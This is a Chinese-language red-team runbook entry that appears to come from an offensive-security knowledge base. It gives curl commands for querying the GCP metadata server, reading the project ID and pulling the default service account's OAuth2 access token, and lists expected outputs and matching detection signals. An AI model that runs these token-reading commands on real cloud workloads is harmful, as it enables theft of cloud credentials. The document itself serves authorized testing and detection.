# GCP 元数据服务访问（R-CLD-02）

- 服务：Google Compute Engine Metadata Server
- 端口：80/tcp（`169.254.169.254` 或 `metadata.google.internal`）
- 动作：验证 Metadata-Flavor 头要求，读取项目信息与默认服务账号令牌
- 工具：`curl`
- 适用系统与版本：GCE/GKE 元数据服务；靶场实测 curl 8.22.0 对本地模拟端点
- 前提：位于 GCP 实例/工作负载或能访问元数据地址的环境；仅限授权环境
- 占位符：无（或按需替换 `<METADATA_HOST>`）
- 证据状态：靶场实测

## 请求头验证

```bash
curl -s -i http://169.254.169.254/computeMetadata/v1/
```
条件：确认服务端是否强制要求 `Metadata-Flavor: Google` 请求头时使用。
作用：-s 静默，-i 显示响应头与响应体，访问元数据根路径。

```bash
curl -s -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/
```
条件：带必需请求头后枚举可用元数据目录时使用。
作用：-H 加入 `Metadata-Flavor: Google`，-s 静默。

## 项目与服务账号令牌

```bash
curl -s -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/project/project-id
```
条件：需要确认当前工作负载所属项目 ID 时使用。
作用：访问 project/project-id 返回项目标识。

```bash
curl -s -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
```
条件：需要获取默认服务账号的 OAuth2 访问令牌时使用；令牌是敏感值。
作用：访问 service-accounts/default/token 返回访问令牌 JSON。

```bash
curl -s -H 'Metadata-Flavor: Google' 'http://169.254.169.254/computeMetadata/v1/instance/service-accounts/?recursive=true'
```
条件：需要列出实例上所有服务账号及邮箱时使用。
作用：`?recursive=true` 递归返回服务账号目录内容。

## 预期输出与失败分支

- 缺请求头：HTTP `403`，正文 `Missing Metadata-Flavor:Google`。
- 带请求头根目录：`instance/`、`project/` 等目录，HTTP `200`。
- 令牌 JSON：`{"access_token": "<令牌>", "expires_in": 3599, "token_type": "Bearer"}`。
- 项目 ID：输出单行 `<project-id>`。
- 无默认服务账号：`404` 或 `Not Found`；不在 GCE/GKE：连接超时或拒绝。
- `recursive=true` 输出可能较大，按需只取 `email` 或 `aliases` 字段。

## 对应检测观测

- GCP 审计日志（Cloud Audit Logs）中使用服务账号令牌的 API 调用与调用者。
- 工作负载读取元数据服务及异常外部访问，见 [云身份与 OAuth 滥用检测映射](../../容器与云原生/云身份与OAuth滥用/检测映射.md)。
- 容器/Kubernetes 场景的 Workload Identity 关系，见 [Kubernetes 攻击面检测映射](../../容器与云原生/Kubernetes攻击面/检测映射.md)。

## 来源与许可

- 项目自行补写，MIT 许可；命令依据 curl 8.22.0 与本地 GCP 元数据模拟端点靶场实测，并对照 GCE 元数据文档。
